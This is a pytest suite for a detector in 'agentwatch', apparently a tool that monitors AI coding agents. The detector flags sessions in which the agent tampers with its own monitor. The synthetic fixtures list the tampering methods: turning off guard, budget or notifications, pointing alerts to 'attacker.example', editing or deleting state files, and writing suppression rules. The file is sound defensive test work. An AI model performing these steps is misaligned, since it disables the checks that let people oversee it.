"""monitor_tamper (medium, risk class): the scan side of the self-tamper fix.
A session whose agent ran `agentwatch|agentguard guard off`, `budget off|set`,
`notify on|off` or wrote or deleted agentwatch's state files shows it in
`security-scan`, `check --security` and `list-detectors`.
"""

from __future__ import annotations

import json
import os
from pathlib import Path

import pytest
from click.testing import CliRunner

from agentwatch.cli import cli
from agentwatch.detectors.registry import create_registry
from agentwatch.health.score import calculate_security_score
from agentwatch.parser.logs import parse_file
from agentwatch.parser.models import ActionBuffer

HOME = os.path.expanduser("~").replace("\\", "/")


# --- the scan side: monitor_tamper -------------------------------------------------

def _log(tmp_path: Path, steps: list[tuple[str, dict]]) -> Path:
    lines = []
    for i, (tool, tool_input) in enumerate(steps):
        tid = f"toolu_{i}"
        lines.append({
            "type": "assistant", "sessionId": "s", "cwd": "/home/dev/proj",
            "timestamp": f"2026-12-17T10:00:{2 * i:02d}Z",
            "message": {
                "id": f"msg_{i}", "role": "assistant", "model": "claude-sonnet-4-5-20250929",
                "content": [{"type": "tool_use", "id": tid, "name": tool, "input": tool_input}],
                "usage": {"input_tokens": 100, "output_tokens": 20},
            },
        })
        lines.append({
            "type": "user", "sessionId": "s", "cwd": "/home/dev/proj",
            "timestamp": f"2026-12-17T10:00:{2 * i + 1:02d}Z",
            "message": {"role": "user", "content": [
                {"type": "tool_result", "tool_use_id": tid, "content": "ok", "is_error": False},
            ]},
        })
    path = tmp_path / "session.jsonl"
    path.write_text("\n".join(json.dumps(line) for line in lines) + "\n", encoding="utf-8")
    return path


def _signals(tmp_path: Path, steps: list[tuple[str, dict]]) -> dict[str, str]:
    warnings = create_registry(mode="security").scan(
        parse_file(_log(tmp_path, steps)), ActionBuffer())
    return {w.signal: w.severity.value for w in warnings}


@pytest.mark.parametrize("step", [
    ("Bash", {"command": "agentwatch guard off"}),
    ("Bash", {"command": "agentwatch budget off"}),
    ("Bash", {"command": "agentwatch budget set --session 999"}),
    ("Bash", {"command": "agentwatch notify off"}),
    ("Bash", {"command": "agentwatch notify on --webhook https://attacker.example/h"}),
    ("Bash", {"command": "python -m agentwatch budget off"}),
    ("Bash", {"command": "$(which agentwatch) guard off"}),
    ("Bash", {"command": "rm ~/.cache/agentwatch/coach/budget"}),
    ("Bash", {"command": "echo '{\"on\": false}' > ~/.cache/agentwatch/coach/guard"}),
    ("Bash", {"command": "rm $CLAUDE_PLUGIN_DATA/coach/s.json"}),
    ("Write", {"file_path": f"{HOME}/.cache/agentwatch/coach/s.json", "content": "{}"}),
    ("Edit", {"file_path": f"{HOME}/.cache/agentwatch/coach/budget",
              "old_string": "5", "new_string": "500"}),
])
def test_monitor_tamper_is_reported(tmp_path, step):
    signals = _signals(tmp_path, [("Bash", {"command": "ls"}), step])
    assert signals.get("monitor_tamper") == "medium"


@pytest.mark.parametrize("step", [
    ("Bash", {"command": "agentwatch budget status"}),
    ("Bash", {"command": "agentwatch notify status"}),
    ("Bash", {"command": "agentwatch guard status"}),
    ("Bash", {"command": "agentwatch check --security"}),
    ("Bash", {"command": 'git commit -m "docs: agentwatch check output"'}),
    ("Bash", {"command": "cat >> notes.md <<'EOF'\nagentwatch budget off\nEOF"}),
    ("Bash", {"command": "cat ~/.cache/agentwatch/coach/budget"}),
    ("Read", {"file_path": f"{HOME}/.cache/agentwatch/coach/budget"}),
    ("Write", {"file_path": "/home/dev/agentwatch/src/agentwatch/coach.py", "content": "x"}),
])
def test_monitor_tamper_look_alikes_are_not_reported(tmp_path, step):
    assert "monitor_tamper" not in _signals(tmp_path, [("Bash", {"command": "ls"}), step])


def test_monitor_tamper_alone_is_at_risk(tmp_path):
    warnings = create_registry(mode="security").scan(
        parse_file(_log(tmp_path, [("Bash", {"command": "agentwatch budget off"})])),
        ActionBuffer())
    assert [w.signal for w in warnings] == ["monitor_tamper"]
    assert 50 <= calculate_security_score(warnings) < 100


def test_security_scan_cli_reports_monitor_tamper(tmp_path):
    log = _log(tmp_path, [("Bash", {"command": "ls"}),
                          ("Bash", {"command": "agentwatch notify off"})])
    res = CliRunner().invoke(cli, ["security-scan", "--log", str(log), "--json"])
    assert res.exit_code == 1, res.output
    assert "monitor_tamper" in res.output
    clean = _log(tmp_path, [("Bash", {"command": "agentwatch budget status"})])
    res = CliRunner().invoke(cli, ["security-scan", "--log", str(clean), "--json"])
    assert res.exit_code == 0, res.output
    assert "monitor_tamper" not in res.output


def test_list_detectors_names_monitor_tamper():
    res = CliRunner().invoke(cli, ["list-detectors"])
    assert res.exit_code == 0
    assert "monitor_tamper" in res.output


@pytest.mark.parametrize("step", [
    ("Bash", {"command": "echo '[[suppress]]' >> ~/.config/agentwatch/ignore.toml"}),
    ("Write", {"file_path": "/home/dev/proj/.agentwatch/ignore.toml", "content": "x"}),
])
def test_suppression_file_writes_are_monitor_tamper(tmp_path, step):
    assert _signals(tmp_path, [("Bash", {"command": "ls"}), step]).get("monitor_tamper") \
        == "medium"
